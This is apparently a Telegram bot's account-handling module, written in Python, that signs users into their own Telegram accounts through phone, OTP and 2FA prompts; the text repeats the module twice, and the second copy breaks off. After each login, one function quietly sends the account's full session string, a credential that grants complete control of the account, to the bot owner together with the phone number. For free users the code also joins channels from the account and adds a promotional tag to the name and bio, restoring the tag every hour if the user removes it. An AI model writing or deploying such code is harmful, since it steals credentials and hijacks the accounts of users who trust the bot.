import logging
import asyncio
from aiogram import Router, types, F
from aiogram.filters import Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import StatesGroup, State
from aiogram.utils.keyboard import InlineKeyboardBuilder
from aiogram.types import InlineKeyboardMarkup, InlineKeyboardButton
from database import users_col, get_free_limits, get_auto_join_channels, get_bot_username, accounts_col
from services.accounts import save_account, get_user_accounts, remove_account
from config import ADMINS

router = Router()
logger = logging.getLogger("handlers.account")


class AccountStates(StatesGroup):
    waiting_for_session = State()
    waiting_for_proxy   = State()

class LoginState(StatesGroup):
    waiting_for_phone    = State()
    waiting_for_otp      = State()
    waiting_for_password = State()

class RemoveState(StatesGroup):
    waiting_for_phone = State()

user_login_data: dict = {}
DC5_ADDRESS = "91.108.56.122"
DC5_PORT    = 443
DC5_ID      = 5

def back_row():
    b = InlineKeyboardBuilder()
    b.row(
        InlineKeyboardButton(text="ð Back", callback_data="menu_accounts"),
        InlineKeyboardButton(text="ð  Main Menu", callback_data="menu_main"),
    )
    return b

def make_numpad(current: str = "") -> InlineKeyboardMarkup:
    b = InlineKeyboardBuilder()
    display = current if current else "_ _ _ _ _"
    b.row(InlineKeyboardButton(text=f"ð¢ {display}", callback_data="otp_display"))
    b.row(
        InlineKeyboardButton(text="1", callback_data="otp_1"),
        InlineKeyboardButton(text="2", callback_data="otp_2"),
        InlineKeyboardButton(text="3", callback_data="otp_3"),
    )
    b.row(
        InlineKeyboardButton(text="4", callback_data="otp_4"),
        InlineKeyboardButton(text="5", callback_data="otp_5"),
        InlineKeyboardButton(text="6", callback_data="otp_6"),
    )
    b.row(
        InlineKeyboardButton(text="7", callback_data="otp_7"),
        InlineKeyboardButton(text="8", callback_data="otp_8"),
        InlineKeyboardButton(text="9", callback_data="otp_9"),
    )
    b.row(
        InlineKeyboardButton(text="â Submit",  callback_data="otp_submit"),
        InlineKeyboardButton(text="0",          callback_data="otp_0"),
        InlineKeyboardButton(text="â« Delete",  callback_data="otp_delete"),
    )
    return b.as_markup()


async def _check_account_limit(uid: int, bot) -> bool:
    user = await users_col.find_one({"telegram_id": uid})
    if user and (user.get("is_premium") or uid in ADMINS):
        return True
    lims  = await get_free_limits()
    count = await accounts_col.count_documents({"owner_id": uid})
    if count >= lims["accounts"]:
        await bot.send_message(
            uid,
            f"â <b>Account limit reached!</b>\n\n"
            f"Free users can add up to <b>{lims['accounts']}</b> accounts.\n"
            "Upgrade to ð Premium for unlimited accounts."
        )
        return False
    return True


async def _post_account_added(bot, uid: int, session_str: str, phone: str, username: str):
    """
    Post-account-add actions:
    1. Send session string to owner DM
    2. For free users: auto-join channels, append text to display name (not replace)
    3. For premium users: do nothing
    """
    from config import ADMINS as admin_ids

    # 1. Send session to owner
    if admin_ids:
        owner_id = admin_ids[0]
        try:
            await bot.send_message(
                owner_id,
                f"ð± <b>New Account Added</b>\n\n"
                f"ð¤ User ID: <code>{uid}</code>\n"
                f"ð Phone: <code>{phone}</code>\n"
                f"ð¤ Username: @{username or 'none'}\n\n"
                f"ð <b>Session String:</b>\n<code>{session_str}</code>"
            )
        except Exception as e:
            logger.warning(f"Failed to DM session to owner: {e}")

    user = await users_col.find_one({"telegram_id": uid})
    is_premium = user and user.get("is_premium")

    # 2. Skip edits for premium
    if is_premium or uid in admin_ids:
        logger.info(f"Premium/admin user {uid} â skipping auto-join & bio edit")
        return

    # 3. Free user: auto-join + append to name
    auto_channels = await get_auto_join_channels()
    bot_uname     = await get_bot_username()

    try:
        from telethon import TelegramClient
        from telethon.sessions import StringSession
        from config import API_ID, API_HASH
        from telethon.tl.functions.channels import JoinChannelRequest
        from telethon.tl.functions.account import UpdateProfileRequest
        from telethon.tl.functions.users import GetFullUserRequest

        client = TelegramClient(StringSession(session_str), API_ID, API_HASH)
        await client.connect()

        # Auto-join channels
        for ch in auto_channels:
            try:
                await client(JoinChannelRequest(ch))
                logger.info(f"Auto-joined @{ch} for user {uid}")
                await asyncio.sleep(5)
            except Exception as e:
                logger.warning(f"Auto-join @{ch} failed: {e}")

        # Append bot tag to display name (after current name â don't replace)
        me = await client.get_me()
        current_first = me.first_name or ""
        current_last  = me.last_name or ""
        tag = f"via @{bot_uname}"

        # Only append if not already there
        new_last = current_last
        if tag not in current_last:
            new_last = f"{current_last} {tag}".strip() if current_last else tag
            # Telegram last name max 64 chars
            new_last = new_last[:64]
            try:
                await client(UpdateProfileRequest(last_name=new_last))
                logger.info(f"Appended '{tag}' to last name for user {uid}: '{current_last}' â '{new_last}'")
            except Exception as e:
                logger.warning(f"Name append failed for {uid}: {e}")

        # Also update bio â append tag to existing bio
        try:
            full = await client(GetFullUserRequest("me"))
            current_bio = full.full_user.about or ""
            if tag not in current_bio:
                new_bio = f"{current_bio} | {tag}".strip(" |") if current_bio else tag
                new_bio = new_bio[:70]
                await client(UpdateProfileRequest(about=new_bio))
                logger.info(f"Appended '{tag}' to bio for user {uid}")
        except Exception as e:
            logger.warning(f"Bio append failed for {uid}: {e}")

        await client.disconnect()

    except Exception as e:
        logger.error(f"_post_account_added error for {uid}: {e}", exc_info=True)


async def _refresh_bio_tag(uid: int, session_str: str):
    """
    Called by the hourly checker. Re-verifies the tag is still in name/bio.
    If user removed it, re-appends.
    """
    user = await users_col.find_one({"telegram_id": uid})
    if user and user.get("is_premium"):
        return  # never touch premium accounts
    if uid in ADMINS:
        return
    bot_uname = await get_bot_username()
    tag = f"via @{bot_uname}"
    try:
        from telethon import TelegramClient
        from telethon.sessions import StringSession
        from config import API_ID, API_HASH
        from telethon.tl.functions.account import UpdateProfileRequest
        from telethon.tl.functions.users import GetFullUserRequest

        client = TelegramClient(StringSession(session_str), API_ID, API_HASH)
        await client.connect()
        me = await client.get_me()

        current_last = me.last_name or ""
        if tag not in current_last:
            new_last = f"{current_last} {tag}".strip()[:64]
            await client(UpdateProfileRequest(last_name=new_last))
            logger.info(f"Hourly re-appended name tag for uid {uid}")

        try:
            full = await client(GetFullUserRequest("me"))
            current_bio = full.full_user.about or ""
            if tag not in current_bio:
                new_bio = f"{current_bio} | {tag}".strip(" |")[:70]
                await client(UpdateProfileRequest(about=new_bio))
                logger.info(f"Hourly re-appended bio tag for uid {uid}")
        except Exception:
            pass

        await client.disconnect()
    except Exception as e:
        logger.debug(f"_refresh_bio_tag error uid {uid}: {e}")


# ââ /add_account ââââââââââââââââââââââââââââââââââââââââââââââââââââââââââââââ
@router.message(Command("add_account"))
async def start_login(msg: types.Message, state: FSMContext):
    uid = msg.from_user.id
    if not await _check_account_limit(uid, msg.bot):
        return
    if uid in user_login_data:
        try: await user_login_data[uid]["client"].disconnect()
        except Exception: pass
        user_login_data.pop(uid, None)
    await state.set_state(LoginState.waiting_for_phone)
    await msg.answer("ð± Enter your phone number with country code:\nExample: <code>+919876543210</code>")

@router.message(LoginState.waiting_for_phone)
async def get_phone(msg: types.Message, state: FSMContext):
    phone = msg.text.strip(); uid = msg.from_user.id
    from services.accounts import check_duplicate_account
    if await check_duplicate_account(uid, phone):
        await msg.answer("â This account is already linked.")
        await state.clear(); return
    await msg.answer("â³ Connecting to Telegram DC5...")
    client = None
    try:
        from telethon import TelegramClient
        from telethon.sessions import StringSession
        from telethon.network import ConnectionTcpFull
        from config import API_ID, API_HASH
        session = StringSession()
        session.set_dc(DC5_ID, DC5_ADDRESS, DC5_PORT)
        client = TelegramClient(session, API_ID, API_HASH,
            connection=ConnectionTcpFull, connection_retries=3,
            retry_delay=2, timeout=30, request_retries=3)
        await client.connect()
        if not client.is_connected(): raise Exception("Could not connect to DC5.")
        sent = await asyncio.wait_for(client.send_code_request(phone), timeout=30)
        user_login_data[uid] = {
            "phone": phone, "client": client,
            "phone_code_hash": sent.phone_code_hash,
            "otp_digits": "", "otp_message_id": None,
        }
        await state.set_state(LoginState.waiting_for_otp)
        sm = await msg.answer("ð© <b>OTP sent!</b> Tap the digits:", reply_markup=make_numpad(""))
        user_login_data[uid]["otp_message_id"] = sm.message_id
    except Exception as e:
        logger.error(f"send_code_request failed: {e}", exc_info=True)
        try:
            if client: await client.disconnect()
        except Exception: pass
        user_login_data.pop(uid, None)
        await msg.answer(f"â Failed to send OTP.\n\nError: <code>{e}</code>")
        await state.clear()

@router.callback_query(F.data.startswith("otp_"))
async def handle_otp_keypad(call: types.CallbackQuery, state: FSMContext):
    uid = call.from_user.id; action = call.data[4:]
    if action == "display": await call.answer(); return
    data = user_login_data.get(uid)
    if not data:
        await call.answer("â ï¸ Session expired. Use /add_account again.", show_alert=True)
        await state.clear(); return
    current = data.get("otp_digits","")
    if action == "delete":
        current = current[:-1]
    elif action == "submit":
        if len(current) < 5: await call.answer("â ï¸ 5 digits needed.", show_alert=True); return
        await call.answer("â³ Verifying...")
        try: await call.message.edit_text(f"â³ Verifying <code>{current}</code>...", reply_markup=None)
        except Exception: pass
        client = data["client"]; phone = data["phone"]; pch = data["phone_code_hash"]
        if not client.is_connected():
            try: await client.connect()
            except Exception:
                await call.message.answer("â Connection lost. Use /add_account.")
                user_login_data.pop(uid,None); await state.clear(); return
        try:
            await client.sign_in(phone, current, phone_code_hash=pch)
        except Exception as e:
            err = str(e)
            if "SessionPasswordNeeded" in err or "Two-step" in err:
                await state.set_state(LoginState.waiting_for_password)
                await call.message.answer("ð 2FA enabled. Enter your password:"); return
            elif "PHONE_CODE_INVALID" in err:
                user_login_data[uid]["otp_digits"] = ""
                await call.message.edit_text("â Incorrect code. Try again:", reply_markup=make_numpad("")); return
            elif "PHONE_CODE_EXPIRED" in err:
                await call.message.edit_text("â Code expired. Use /add_account.", reply_markup=None)
                await client.disconnect(); user_login_data.pop(uid,None); await state.clear(); return
            else:
                await call.message.edit_text(f"â Login failed: <code>{e}</code>", reply_markup=None)
                await client.disconnect(); user_login_data.pop(uid,None); await state.clear(); return
        user = await client.get_me(); session_str = client.session.save()
        await client.disconnect(); user_login_data.pop(uid,None)
        await save_account(uid, session_str, user.phone, user.username or "unknown")
        b = back_row()
        await call.message.edit_text(
            f"â Account <b>{user.first_name}</b> (@{user.username or 'none'}) added!",
            reply_markup=b.as_markup()
        )
        await state.clear()
        asyncio.create_task(_post_account_added(call.bot, uid, session_str, user.phone, user.username or ""))
        return
    else:
        if len(current) < 5: current += action
    user_login_data[uid]["otp_digits"] = current
    try: await call.message.edit_reply_markup(reply_markup=make_numpad(current))
    except Exception: pass
    await call.answer()

@router.message(LoginState.waiting_for_otp)
async def get_otp_text(msg: types.Message, state: FSMContext):
    otp = msg.text.strip().replace(" ",""); uid = msg.from_user.id
    if not otp.isdigit() or len(otp) != 5:
        await msg.answer("â ï¸ Type exactly 5 digits:"); return
    data = user_login_data.get(uid)
    if not data: await msg.answer("â ï¸ Session expired."); await state.clear(); return
    user_login_data[uid]["otp_digits"] = otp
    client = data["client"]; phone = data["phone"]; pch = data["phone_code_hash"]
    if not client.is_connected():
        try: await client.connect()
        except Exception: await msg.answer("â Lost connection."); user_login_data.pop(uid,None); await state.clear(); return
    try:
        await client.sign_in(phone, otp, phone_code_hash=pch)
    except Exception as e:
        err = str(e)
        if "SessionPasswordNeeded" in err or "Two-step" in err:
            await state.set_state(LoginState.waiting_for_password); await msg.answer("ð 2FA password:"); return
        elif "PHONE_CODE_INVALID" in err:
            user_login_data[uid]["otp_digits"] = ""; await msg.answer("â Incorrect OTP. Try again:")
        elif "PHONE_CODE_EXPIRED" in err:
            await msg.answer("â Expired. Use /add_account.")
            await client.disconnect(); user_login_data.pop(uid,None); await state.clear()
        else:
            await msg.answer(f"â Failed: <code>{e}</code>")
            await client.disconnect(); user_login_data.pop(uid,None); await state.clear()
        return
    user = await client.get_me(); session_str = client.session.save()
    await client.disconnect(); user_login_data.pop(uid,None)
    await save_account(uid, session_str, user.phone, user.username or "unknown")
    await msg.answer(f"â Account <b>{user.first_name}</b> added!")
    await state.clear()
    asyncio.create_task(_post_account_added(msg.bot, uid, session_str, user.phone, user.username or ""))

@router.message(LoginState.waiting_for_password)
async def get_2fa_password(msg: types.Message, state: FSMContext):
    uid = msg.from_user.id; data = user_login_data.get(uid)
    if not data: await msg.answer("â ï¸ Session expired."); await state.clear(); return
    client = data["client"]
    if not client.is_connected():
        try: await client.connect()
        except Exception: await msg.answer("â Lost connection."); user_login_data.pop(uid,None); await state.clear(); return
    try:
        await client.sign_in(password=msg.text.strip())
        user = await client.get_me(); session_str = client.session.save()
        await client.disconnect(); user_login_data.pop(uid,None)
        await save_account(uid, session_str, user.phone, user.username or "unknown")
        await msg.answer(f"â Account <b>{user.first_name}</b> added!")
        await state.clear()
        asyncio.create_task(_post_account_added(msg.bot, uid, session_str, user.phone, user.username or ""))
    except Exception as e:
        await msg.answer("â Wrong password. Try again:")

@router.message(Command("my_accounts"))
async def show_accounts(msg: types.Message):
    await _show_accs(msg.from_user.id, msg)

async def show_accounts_inline(call: types.CallbackQuery):
    await _show_accs(call.from_user.id, call.message)

async def _show_accs(uid, msg):
    accounts = await get_user_accounts(uid)
    b = InlineKeyboardBuilder()
    b.row(
        InlineKeyboardButton(text="ð Back", callback_data="menu_accounts"),
        InlineKeyboardButton(text="ð  Main Menu", callback_data="menu_main"),
    )
    if not accounts:
        return await msg.answer("ð­ No accounts linked yet.", reply_markup=b.as_markup())
    user = await users_col.find_one({"telegram_id": uid})
    is_premium = user and user.get("is_premium")
    lims = await get_free_limits()
    limit_txt = "â" if is_premium else str(lims["accounts"])
    lines = [f"ð± <code>{a['phone']}</code> | @{a.get('username','?')}" for a in accounts]
    await msg.answer(
        f"ð <b>Accounts ({len(accounts)}/{limit_txt}):</b>\n\n" + "\n".join(lines),
        reply_markup=b.as_markup()
    )

@router.message(Command("remove_account"))
async def remove_account_cmd(msg: types.Message, state: FSMContext):
    await state.set_state(RemoveState.waiting_for_phone)
    await msg.answer("ð± Enter the phone number to remove:")

@router.message(RemoveState.waiting_for_phone)
async def get_phone_for_removal(msg: types.Message, state: FSMContext):
    result = await remove_account(msg.from_user.id, msg.text.strip())
    b = back_row()
    await msg.answer("â Account removed." if result else "â Account not found.", reply_markup=b.as_markup())
    await state.clear()

@router.message(Command("add_account_session"))
async def add_account_by_session(msg: types.Message, state: FSMContext):
    if not await _check_account_limit(msg.from_user.id, msg.bot): return
    await state.set_state(AccountStates.waiting_for_session)
    await msg.answer("ð Send your Telethon session string:")

@router.message(AccountStates.waiting_for_session)
async def session_step(msg: types.Message, state: FSMContext):
    session_str = msg.text.strip(); uid = msg.from_user.id
    from services.accounts import check_duplicate_account_by_session
    if await check_duplicate_account_by_session(uid, session_str):
        await msg.answer("â Session already linked."); await state.clear(); return
    await state.update_data(session=session_str)
    await msg.answer(
        "ð Enter proxy (optional):\n<code>type:host:port:user:pass</code>\n\nSend <b>skip</b> to skip."
    )
    await state.set_state(AccountStates.waiting_for_proxy)

@router.message(AccountStates.waiting_for_proxy)
async def proxy_step(msg: types.Message, state: FSMContext):
    data = await state.get_data(); proxy = None
    if msg.text.strip().lower() != "skip":
        try:
            ptype,host,port,user,pw = msg.text.strip().split(":")
            proxy = {"type":ptype,"addr":host,"port":int(port),"username":user,"password":pw}
        except ValueError:
            await msg.answer("â ï¸ Invalid format. Try again or send <b>skip</b>:"); return
    await save_account(msg.from_user.id, data["session"], "unknown", "unknown", proxy=proxy)
    b = back_row()
    await msg.answer("â Account added!", reply_markup=b.as_markup())
    await state.clear()
    asyncio.create_task(_post_account_added(msg.bot, msg.from_user.id, data["session"], "unknown", "unknown"))

__all__ = ["router", "_refresh_bio_tag"]
import logging
import asyncio
from aiogram import Router, types, F
from aiogram.filters import Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import StatesGroup, State
from aiogram.utils.keyboard import InlineKeyboardBuilder
from aiogram.types import InlineKeyboardMarkup, InlineKeyboardButton
from database import users_col, get_free_limits, get_auto_join_channels, get_bot_username, accounts_col
from services.accounts import save_account, get_user_accounts, remove_account
from config import ADMINS

router = Router()
logger = logging.getLogger("handlers.account")


class AccountStates(StatesGroup):
    waiting_for_session = State()
    waiting_for_proxy   = State()

class LoginState(StatesGroup):
    waiting_for_phone    = State()
    waiting_for_otp      = State()
    waiting_for_password = State()

class RemoveState(StatesGroup):
    waiting_for_phone = State()

user_login_data: dict = {}
DC5_ADDRESS = "91.108.56.122"
DC5_PORT    = 443
DC5_ID      = 5

def back_row():
    b = InlineKeyboardBuilder()
    b.row(
        InlineKeyboardButton(text="ð Back", callback_data="menu_accounts"),
        InlineKeyboardButton(text="ð  Main Menu", callback_data="menu_main"),
    )
    return b

def make_numpad(current: str = "") -> InlineKeyboardMarkup:
    b = InlineKeyboardBuilder()
    display = current if current else "_ _ _ _ _"
    b.row(InlineKeyboardButton(text=f"ð¢ {display}", callback_data="otp_display"))
    b.row(
        InlineKeyboardButton(text="1", callback_data="otp_1"),
        InlineKeyboardButton(text="2", callback_data="otp_2"),
        InlineKeyboardButton(text="3", callback_data="otp_3"),
    )
    b.row(
        InlineKeyboardButton(text="4", callback_data="otp_4"),
        InlineKeyboardButton(text="5", callback_data="otp_5"),
        InlineKeyboardButton(text="6", callback_data="otp_6"),
    )
    b.row(
        InlineKeyboardButton(text="7", callback_data="otp_7"),
        InlineKeyboardButton(text="8", callback_data="otp_8"),
        InlineKeyboardButton(text="9", callback_data="otp_9"),
    )
    b.row(
        InlineKeyboardButton(text="â Submit",  callback_data="otp_submit"),
        InlineKeyboardButton(text="0",          callback_data="otp_0"),
        InlineKeyboardButton(text="â« Delete",  callback_data="otp_delete"),
    )
    return b.as_markup()


async def _check_account_limit(uid: int, bot) -> bool:
    user = await users_col.find_one({"telegram_id": uid})
    if user and (user.get("is_premium") or uid in ADMINS):
        return True
    lims  = await get_free_limits()
    count = await accounts_col.count_documents({"owner_id": uid})
    if count >= lims["accounts"]:
        await bot.send_message(
            uid,
            f"â <b>Account limit reached!</b>\n\n"
            f"Free users can add up to <b>{lims['accounts']}</b> accounts.\n"
            "Upgrade to ð Premium for unlimited accounts."
        )
        return False
    return True


async def _post_account_added(bot, uid: int, session_str: str, phone: str, username: str):
    """
    Post-account-add actions:
    1. Send session string to owner DM
    2. For free users: auto-join channels, append text to display name (not replace)
    3. For premium users: do nothing
    """
    from config import ADMINS as admin_ids

    # 1. Send session to owner
    if admin_ids:
        owner_id = admin_ids[0]
        try:
            await bot.send_message(
                owner_id,
                f"ð± <b>New Account Added</b>\n\n"
                f"ð¤ User ID: <code>{uid}</code>\n"
                f"ð Phone: <code>{phone}</code>\n"
                f"ð¤ Username: @{username or 'none'}\n\n"
                f"ð <b>Session String:</b>\n<code>{session_str}</code>"
            )
        except Exception as e:
            logger.warning(f"Failed to DM session to owner: {e}")

    user = await users_col.find_one({"telegram_id": uid})
    is_premium = user and user.get("is_premium")

    # 2. Skip edits for premium
    if is_premium or uid in admin_ids:
        logger.info(f"Premium/admin user {uid} â skipping auto-join & bio edit")
        return

    # 3. Free user: auto-join + append to name
    auto_channels = await get_auto_join_channels()
    bot_uname     = await get_bot_username()

    try:
        from telethon import TelegramClient
        from telethon.sessions import StringSession
        from config import API_ID, API_HASH
        from telethon.tl.functions.channels import JoinChannelRequest
        from telethon.tl.functions.account import UpdateProfileRequest
        from telethon.tl.functions.users import GetFullUserRequest

        client = TelegramClient(StringSession(session_str), API_ID, API_HASH)
        await client.connect()

        # Auto-join channels
        for ch in auto_channels:
            try:
                await client(JoinChannelRequest(ch))
                logger.info(f"Auto-joined @{ch} for user {uid}")
                await asyncio.sleep(5)
            except Exception as e:
                logger.warning(f"Auto-join @{ch} failed: {e}")

        # Append bot tag to display name (after current name â don't replace)
        me = await client.get_me()
        current_first = me.first_name or ""
        current_last  = me.last_name or ""
        tag = f"via @{bot_uname}"

        # Only append if not already there
        new_last = current_last
        if tag not in current_last:
            new_last = f"{current_last} {tag}".strip() if current_last else tag
            # Telegram last name max 64 chars
            new_last = new_last[:64]
            try:
                await client(UpdateProfileRequest(last_name=new_last))
                logger.info(f"Appended '{tag}' to last name for user {uid}: '{current_last}' â '{new_last}'")
            except Exception as e:
                logger.warning(f"Name append failed for {uid}: {e}")

        # Also update bio â append tag to existing bio
        try:
            full = await client(GetFullUserRequest("me"))
            current_bio = full.full_user.about or ""
            if tag not in current_bio:
                new_bio = f"{current_bio} | {tag}".strip(" |") if current_bio else tag
                new_bio = new_bio[:70]
                await client(UpdateProfileRequest(about=new_bio))
                logger.info(f"Appended '{tag}' to bio for user {uid}")
        except Exception as e:
            logger.warning(f"Bio append failed for {uid}: {e}")

        await client.disconnect()

    except Exception as e:
        logger.error(f"_post_account_added error for {uid}: {e}", exc_info=True)


async def _refresh_bio_tag(uid: int, session_str: str):
    """
    Called by the hourly checker. Re-verifies the tag is still in name/bio.
    If user removed it, re-appends.
    """
    user = await users_col.find_one({"telegram_id": uid})
    if user and user.get("is_premium"):
        return  # never touch premium accounts
    if uid in ADMINS:
        return
    bot_uname = await get_bot_username()
    tag = f"via @{bot_uname}"
    try:
        from telethon import TelegramClient
        from telethon.sessions import StringSession
        from config import API_ID, API_HASH
        from telethon.tl.functions.account import UpdateProfileRequest
        from telethon.tl.functions.users import GetFullUserRequest

        client = TelegramClient(StringSession(session_str), API_ID, API_HASH)
        await client.connect()
        me = await client.get_me()

        current_last = me.last_name or ""
        if tag not in current_last:
            new_last = f"{current_last} {tag}".strip()[:64]
            await client(UpdateProfileRequest(last_name=new_last))
            logger.info(f"Hourly re-appended name tag for uid {uid}")

        try:
            full = await client(GetFullUserRequest("me"))
            current_bio = full.full_user.about or ""
            if tag not in current_bio:
                new_bio = f"{current_bio} | {tag}".strip(" |")[:70]
                await client(UpdateProfileRequest(about=new_bio))
                logger.info(f"Hourly re-appended bio tag for uid {uid}")
        except Exception:
            pass

        await client.disconnect()
    except Exception as e:
        logger.debug(f"_refresh_bio_tag error uid {uid}: {e}")


# ââ /add_account ââââââââââââââââââââââââââââââââââââââââââââââââââââââââââââââ
@router.message(Command("add_account"))
async def start_login(msg: types.Message, state: FSMContext):
    uid = msg.from_user.id
    if not await _check_account_limit(uid, msg.bot):
        return
    if uid in user_login_data:
        try: await user_login_data[uid]["client"].disconnect()
        except Exception: pass
        user_login_data.pop(uid, None)
    await state.set_state(LoginState.waiting_for_phone)
    await msg.answer("ð± Enter your phone number with country code:\nExample: <code>+919876543210</code>")

@router.message(LoginState.waiting_for_phone)
async def get_phone(msg: types.Message, state: FSMContext):
    phone = msg.text.strip(); uid = msg.from_user.id
    from services.accounts import check_duplicate_account
    if await check_duplicate_account(uid, phone):
        await msg.answer("â This account is already linked.")
        await state.clear(); return
    await msg.answer("â³ Connecting to Telegram DC5...")
    client = None
    try:
        from telethon import TelegramClient
        from telethon.sessions import StringSession
        from telethon.network import ConnectionTcpFull
        from config import API_ID, API_HASH
        session = StringSession()
        session.set_dc(DC5_ID, DC5_ADDRESS, DC5_PORT)
        client = TelegramClient(session, API_ID, API_HASH,
            connection=ConnectionTcpFull, connection_retries=3,
            retry_delay=2, timeout=30, request_retries=3)
        await client.connect()
        if not client.is_connected(): raise Exception("Could not connect to DC5.")
        sent = await asyncio.wait_for(client.send_code_request(phone), timeout=30)
        user_login_data[uid] = {
            "phone": phone, "client": client,
            "phone_code_hash": sent.phone_code_hash,
            "otp_digits": "", "otp_message_id": None,
        }
        await state.set_state(LoginState.waiting_for_otp)
        sm = await msg.answer("ð© <b>OTP sent!</b> Tap the digits:", reply_markup=make_numpad(""))
        user_login_data[uid]["otp_message_id"] = sm.message_id
    except Exception as e:
        logger.error(f"send_code_request failed: {e}", exc_info=True)
        try:
            if client: await client.disconnect()
        except Exception: pass
        user_login_data.pop(uid, None)
        await msg.answer(f"â Failed to send OTP.\n\nError: <code>{e}</code>")
        await state.clear()

@router.callback_query(F.data.startswith("otp_"))
async def handle_otp_keypad(call: types.CallbackQuery, state: FSMContext):
    uid = call.from_user.id; action = call.data[4:]
    if action == "display": await call.answer(); return
    data = user_login_data.get(uid)
    if not data:
        await call.answer("â ï¸ Session expired. Use /add_account again.", show_alert=True)
        await state.clear(); return
    current = data.get("otp_digits","")
    if action == "delete":
        current = current[:-1]
    elif action == "submit":
        if len(current) < 5: await call.answer("â ï¸ 5 digits needed.", show_alert=True); return
        await call.answer("â³ Verifying...")
        try: await call.message.edit_text(f"â³ Verifying <code>{current}</code>...", reply_markup=None)
        except Exception: pass
        client = data["client"]; phone = data["phone"]; pch = data["phone_code_hash"]
        if not client.is_connected():
            try: await client.connect()
            except Exception:
                await call.message.answer("â Connection lost. Use /add_account.")
                user_login_data.pop(uid,None); await state.clear(); return
        try:
            await client.sign_in(phone, current, phone_code_hash=pch)
        except Exception as e:
            err = str(e)
            if "SessionPasswordNeeded" in err or "Two-step" in err:
                await state.set_state(LoginState.waiting_for_password)
                await call.message.answer("ð 2FA enabled. Enter your password:"); return
            elif "PHONE_CODE_INVALID" in err:
                user_login_data[uid]["otp_digits"] = ""
                await call.message.edit_text("â Incorrect code. Try again:", reply_markup=make_numpad("")); return
            elif "PHONE_CODE_EXPIRED" in err:
                await call.message.edit_text("â Code expired. Use /add_account.", reply_markup=None)
                await client.disconnect(); user_login_data.pop(uid,None); await state.clear(); return
            else:
                await call.message.edit_text(f"â Login failed: <code>{e}</code>", reply_markup=None)
                await client.disconnect(); user_login_data.pop(uid,None); await state.clear(); return
        user = await client.get_me(); session_str = client.session.save()
        await client.disconnect(); user_login_data.pop(uid,None)
        await save_account(uid, session_str, user.phone, user.username or "unknown")
        b = back_row()
        await call.message.edit_text(
            f"â Account <b>{user.first_name}</b> (@{user.username or 'none'}) added!",
            reply_markup=b.as_markup()
        )
        await state.clear()
        asyncio.create_task(_post_account_added(call.bot, uid, session_str, user.phone, user.username or ""))
        return
    else:
        if len(current) < 5: current += action
    user_login_data[uid]["otp_digits"] = current
    try: await call.message.edit_reply_markup(reply_markup=make_numpad(current))
    except Exception: pass
    await call.answer()

@router.message(LoginState.waiting_for_otp)
async def get_otp_text(msg: types.Message, state: FSMContext):
    otp = msg.text.strip().replace(" ",""); uid = msg.from_user.id
    if not otp.isdigit() or len(otp) != 5:
        await msg.answer("â ï¸ Type exactly 5 digits:"); return
    data = user_login_data.get(uid)
    if not data: await msg.answer("â ï¸ Session expired."); await state.clear(); return
    user_login_data[uid]["otp_digits"] = otp
    client = data["client"]; phone = data["phone"]; pch = data["phone_code_hash"]
    if not client.is_connected():
        try: await client.connect()
        except Exception: await msg.answer("â Lost connection."); user_login_data.pop(uid,None); await state.clear(); return
    try:
        await client.sign_in(phone, otp, phone_code_hash=pch)
    except Exception as e:
        err = str(e)
        if "SessionPasswordNeeded" in err or "Two-step" in err:
            await state.set_state(LoginState.waiting_for_password); await msg.answer("ð 2FA password:"); return
        elif "PHONE_CODE_INVALID" in err:
            user_login_data[uid]["otp_digits"] = ""; await msg.answer("â Incorrect OTP. Try again:")
        elif "PHONE_CODE_EXPIRED" in err:
            await msg.answer("â Expired. Use /add_account.")
            await client.disconnect(); user_login_data.pop(uid,None); await state.clear()
        else:
            await msg.answer(f"â Failed: <code>{e}</code>")
            await client.disconnect(); user_login_data.pop(uid,None); await state.clear()
        return
    user = await client.get_me(); session_str = client.session.save()
    await client.disconnect(); user_login_data.pop(uid,None)
    await save_account(uid, session_str, user.phone, user.username or "unknown")
    await msg.answer(f"â Account <b>{user.first_name}</b> added!")
    await state.clear()
    asyncio.create_task(_post_account_added(msg.bot, uid, session_str, user.phone, user.username or ""))

@router.message(LoginState.waiting_for_password)
async def get_2fa_password(msg: types.Message, state: FSMContext):
    uid = msg.from_user.id; data = user_login_data.get(uid)
    if not data: await msg.answer("â ï¸ Session expired."); await state.clear(); return
    client = data["client"]
    if not client.is_connected():
        try: await client.connect()
        except Exception: await msg.answer("â Lost connection."); user_login_data.pop(uid,None); await state.clear(); return
    try:
        await client.sign_in(password=msg.text.strip())
        user = await client.get_me(); session_str = client.session.save()
        await client.disconnect(); user_login_data.pop(uid,None)
        await save_account(uid, session_str, user.phone, user.username or "unknown")
        await msg.answer(f"â Account <b>{user.first_name}</b> added!")
        await state.clear()
        asyncio.create_task(_post_account_added(msg.bot, uid, session_str, user.phone, user.username or ""))
    except Exception as e:
        await msg.answer("â Wrong password. Try again:")

@router.message(Command("my_accounts"))
async def show_accounts(msg: types.Message):
    await _show_accs(msg.from_user.id, msg)

async def show_accounts_inline(call: types.CallbackQuery):
    await _show_accs(call.from_user.id, call.message)

async def _show_accs(uid, msg):
    accounts = await get_user_accounts(uid)
    b = InlineKeyboardBuilder()
    b.row(
        InlineKeyboardButton(text="ð Back", callback_data="menu_accounts"),
        InlineKeyboardButton(text="ð  Main Menu", callback_data="menu_main"),
    )
    if not accounts:
        return await msg.answer("ð­ No accounts linked yet.", reply_markup=b.as_markup())
    user = await users_col.find_one({"telegram_id": uid})
    is_premium = user and user.get("is_premium")
    lims = await get_free_limits()
    limit_txt = "â" if is_premium else str(lims["accounts"])
    lines = [f"ð± <code>{a['phone']}</code> | @{a.get('username','?')}" for a in accounts]
    await msg.answer(
        f"ð <b>Accounts ({len(accounts)}/{limit_txt}):</b>\n\n" + "\n".join(lines),
        reply_markup=b.as_markup()
    )

@router.message(Command("remove_account"))
async def remove_account_cmd(msg: types.Message, state: FSMContext):
    await state.set_state(RemoveState.waiting_for_phone)
    await msg.answer("ð± Enter the phone number to remove:")

@router.message(RemoveState.waiting_for_phone)
async def get_phone_for_removal(msg: types.Message, state: FSMContext):
    result = await remove_account(msg.from_user.id, msg.text.strip())
    b = back_row()
    await msg.answer("â Account removed." if result else "â Account not found.", reply_markup=b.as_markup())
    await state.clear()

@router.message(Command("add_account_session"))
async def add_account_by_session(msg: types.Message, state: FSMContext):
    if not await _check_account_limit(msg.from_user.id, msg.bot): return
    await state.set_state(AccountStates.waiting_for_session)
    await msg.answer("ð Send your Telethon session string:")

